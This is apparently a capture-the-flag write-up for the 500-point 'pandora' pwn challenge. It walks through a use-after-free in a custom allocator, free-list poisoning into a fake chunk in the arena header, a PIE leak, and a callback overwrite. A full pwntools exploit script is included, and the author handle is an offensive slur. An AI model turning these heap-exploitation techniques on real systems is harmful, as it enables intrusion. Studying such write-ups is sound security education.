# pandora — pwn

Author / Team: niggæ  
Category: pwn  
Difficulty: [not shown]  
Points: 500  

---

## 1. Challenge Overview

the challenge text promised "just a little allocator that really, really wants to help," which felt like a nudge to start with the allocator instead of the menu handlers. so i pulled apart the handout first. [binary.zip](binary.zip) unpacked to [extracted/pandora](extracted/pandora), [extracted/libc.so.6](extracted/libc.so.6), and [extracted/ld-linux-x86-64.so.2](extracted/ld-linux-x86-64.so.2), and the binary opened with a small heap menu:

```text
  [1] Allocate
  [2] Edit
  [3] View
  [4] Free
  [5] Reap
  [6] Quit
```

the target was simple: get the remote service to print its `/flag`.

## 2. Initial Analysis

`file` and `readelf` showed the usual hardened shape: a stripped PIE with full RELRO, a non-executable stack, and canary checks in the form of `__stack_chk_fail` in the imports and `fs:0x28` comparisons inside the functions. none of it mattered, because the bug lived in the allocator's bookkeeping.

the free path never cleared the slot table entry. after `Free`, the slot stayed active and still pointed at the same chunk, so `View` and `Edit` happily kept working on freed memory. the menu handed back slot numbers instead of raw pointers, but that was enough: the stale slot reached the freed chunk, which became my edit-after-free primitive. the edit length was clamped to the chunk size, so a classic adjacent-chunk overflow was not going to work.

`View` prints five fields from the chunk header:

```text
magic 00000000cafebabe
cidx  0
size  64
rsv   0000000000000001
data0 00007bd305404460
```

`data0` is the qword at `chunk+0x10`, and on a freshly allocated chunk it still holds the allocator's next-free pointer. the allocator chose a class from the requested size: `<= 0x40` was class 0, `<= 0x80` class 1, `<= 0x100` class 2, and anything larger class 3. each class had a `0x10` header and 16 prelinked chunks. class 0 used `0x40` bytes of data, so the stride was `0x40 + 0x10 = 0x50`, and the chunk bases were:

`arena + 0x4000 + k * 0x50`, for `k = 0..15`.

the head of the free list sat at the last chunk, `k = 15`:

`0x4000 + 15 * 0x50 = 0x4000 + 0x4b0 = 0x44b0`.

and its next pointer was the chunk before it:

`0x44b0 - 0x50 = 0x4460`.

so my first `0x40` allocation popped `arena+0x44b0` and left `data0 = arena+0x4460`. the subtraction pinned down the arena:

`arena = 0x7bd305404460 - 0x4460 = 0x7bd305400000`.

## 3. Methodology

the free-list next pointer and the edit target turned out to be the same qword. `Free` did:

`[chunk+0x10] = class_head; class_head = chunk`

and `Edit` wrote user bytes starting at `chunk+0x10`. with a freed slot i could rewrite the pointer the allocator would follow on the next allocation.

the sequence i was aiming for:

```text
start:      class_head -> 0x44b0 -> 0x4460 -> ...
alloc s0:   returns 0x44b0, class_head = 0x4460, s0.data0 = 0x4460
free s0:    s0.next = 0x4460, class_head = 0x44b0
edit s0:    s0.next = arena+8
alloc #2:   returns 0x44b0, class_head = arena+8
alloc #3:   returns arena+8, class_head = [arena+0x18] = PIE+0x1f70
```

that third allocation was the fake chunk, and it overlapped the arena header:

```text
fake+0x00 = arena+0x08: magic
fake+0x04 = arena+0x0c: cidx
fake+0x06 = arena+0x0e: size
fake+0x08 = arena+0x10: rsv
fake+0x10 = arena+0x18: data0
```

`[arena+0x18]` was initialized to `PIE+0x1f70`, the callback `Quit` would call. viewing the fake slot therefore leaked a PIE pointer, and editing its `data0` overwrote that callback. the plan was:

1. leak the arena from a live class-0 chunk,
2. free it and point its next pointer at `arena+8`,
3. allocate twice so the second allocation lands on a fake chunk at `arena+8`,
4. view the fake chunk to read `[arena+0x18]` and derive the PIE base,
5. edit the fake chunk to swap the callback for the flag writer, then quit.

the first two steps came down to this:

```python
s0 = alloc(p, 0x40)
arena_base = int(view(p, s0)['data0'], 16) - 0x4460
free(p, s0)
edit(p, s0, p64(arena_base + 8))
```

## 4. Exploitation / Solution

the full chain is below. by default it runs against the bundled loader and libc, and it takes a host and port for the remote run:

```python
#!/usr/bin/env python3
import re, sys
from pwn import *

context.log_level = 'info'

def start():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(['./extracted/ld-linux-x86-64.so.2',
                    '--library-path', './extracted',
                    './extracted/pandora'])

def menu(p, choice):
    p.recvuntil(b'> ')
    p.sendline(str(choice).encode())

def alloc(p, size):
    menu(p, 1)
    p.recvuntil(b'size > ')
    p.sendline(str(size).encode())
    line = p.recvuntil(b'\n')
    return int(re.search(rb'slot (\d+)', line).group(1))

def free(p, slot):
    menu(p, 4)
    p.recvuntil(b'slot > ')
    p.sendline(str(slot).encode())
    p.recvuntil(b'ok\n')

def view(p, slot):
    menu(p, 3)
    p.recvuntil(b'slot > ')
    p.sendline(str(slot).encode())
    out = b''.join(p.recvline() for _ in range(5))
    fields = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 2:
            fields[parts[0].decode()] = parts[-1].decode()
    return fields

def edit(p, slot, data):
    menu(p, 2)
    p.recvuntil(b'slot > ')
    p.sendline(str(slot).encode())
    p.recvuntil(b'len > ')
    p.sendline(str(len(data)).encode())
    p.send(data)
    p.recvuntil(b'ok\n')

p = start()

s0 = alloc(p, 0x40)
arena = int(view(p, s0)['data0'], 16) - 0x4460
log.success(f'arena = {arena:#x}')

free(p, s0)
edit(p, s0, p64(arena + 8))

alloc(p, 0x40)          # returns the freed chunk
s2 = alloc(p, 0x40)     # returns the fake chunk at arena+8
pie = int(view(p, s2)['data0'], 16) - 0x1f70
log.success(f'pie = {pie:#x}')

edit(p, s2, p64(pie + 0x2170))
menu(p, 6)
print(p.recvrepeat(3).decode(errors='replace'))
```

after the poison, the first allocation handed back the freed chunk. the second returned the fake chunk at `arena+8`, and `View` read its header:

```text
magic 00000000cafebabe
cidx  31699
size  64
rsv   0000000000000003
data0 00005bc19ac1ff70
```

popping the fake chunk had rewritten `magic`, `size`, and `rsv`. `cidx` still read `31699` (`0x7bd3`), which was the high 16 bits of the 48-bit arena address spilling into the fake header. with the arena base at `0x7bd305400000`, the qword at `arena+8` was `0x00007bd305400000`, its little-endian bytes were `00 00 40 05 d3 7b 00 00`, and the word at `arena+0x0c` came out as `0x7bd3`. that confirmed the fake chunk really sat at `arena+8`.

`data0` held the qword at `arena+0x18`, a pointer to `PIE+0x1f70`:

`pie = 0x5bc19ac1ff70 - 0x1f70 = 0x5bc19ac1e000`.

next i checked what `Quit` does with that pointer:

```text
1b30: mov rax, [0x52f0]      ; arena pointer
1b37: test rax, rax
1b3a: je 1b4c
1b3c: mov rax, [rax+0x18]    ; quit callback
1b40: test rax, rax
1b43: je 1b4c
1b45: mov edi, 1             ; fd = 1
1b4a: call rax
1b4c: xor edi, edi
1b4e: call _exit
```

the callback only had to be nonzero, and it got called with `edi=1`. the default one at `PIE+0x1f70` just built the string `0ARODNAP` and returned, so the leak pointed at code, just not useful code. the function i wanted was at `PIE+0x2170`.

at startup the binary reads `/flag` into `0x5060`, XORs it with an 8-byte key from `getrandom` stored at `arena+0x28`, and keeps the length at `0x5040`. with `B[i]` as the original flag byte and `K[j]` as a key byte, startup computes:

`stored[i] = B[i] ^ K[i & 7]`, for `i = 0..L-1`.

the function at `0x2170` applies the same XOR again and writes each result to the fd passed in `edi`:

`output[i] = stored[i] ^ K[i & 7] = B[i]`.

XOR undoes itself, so the plaintext came back without me ever recovering the key:

```text
217f: mov rax, [0x52f0]      ; arena pointer
219e: mov rax, [rax+0x28]    ; 8-byte xor key
21d6: xor al, [0x5060+rbx]
21dd: call write@plt
```

allocating the fake chunk wrote `magic` at `arena+8`, `size` at `arena+0x0e`, and `rsv` at `arena+0x10`, which clobbered the arena's stored self-pointers at `+8` and `+0x10` but left the key at `+0x28` alone. the new slot's size field said `0x40`, so the 8-byte edit through the fake slot was allowed. the last edit through the fake slot was just `p64(pie_base + 0x2170)`. it overwrote `[arena+0x18]`, and sending `6` made `Quit` call the flag writer with `edi=1`.

i ran the chain locally first with the bundled loader and libc and a placeholder `/flag`. the local service printed `flag{PANDORA_PLACEHOLDER_local_testing_only}`, which proved the callback path worked before i touched the remote target. the remote run ended with:

```text
RAIJIN{84c9d935-0a18-4b12-a56a-1dca918be3ce}
```

## 5. Flag

on the remote, the overwritten `Quit` callback ran the binary's own flag writer and printed the flag. that writer applied the startup XOR again to the in-memory copy of `/flag`, so the output was plaintext and i never needed the key. the exact output:

```text
RAIJIN{84c9d935-0a18-4b12-a56a-1dca918be3ce}
```

## 6. Lessons Learned

the bug was never a heap overflow. `Free` left the slot active and `Edit` still wrote to the chunk, which put the free-list next pointer at `chunk+0x10` directly in my hands. next time a custom allocator shows up behind a menu, i will check the free path first: does it invalidate the slot, does it clear the user pointer, and can `Edit` still reach the chunk?

the fake chunk inside the arena header was the other good find. it leaked the PIE callback and gave me a controlled write to `[arena+0x18]` without a ROP chain. i never tested a ROP chain; the callback overwrite was enough, and the startup code installs a seccomp filter with `prctl(PR_SET_SECCOMP, ...)`, so the smaller path looked better anyway.

the first chunk's `data0` was a real arena pointer, not garbage. the allocator prelinks each class's chunks, so the first allocation still carries the previous free chunk in its data. next time i will look at that prelinked list before writing off a fresh `data0` as unused.

## 7. References

- [pwntools](https://github.com/Gallopsled/pwntools)
- [GNU binutils](https://www.gnu.org/software/binutils/) for `readelf` and `objdump`
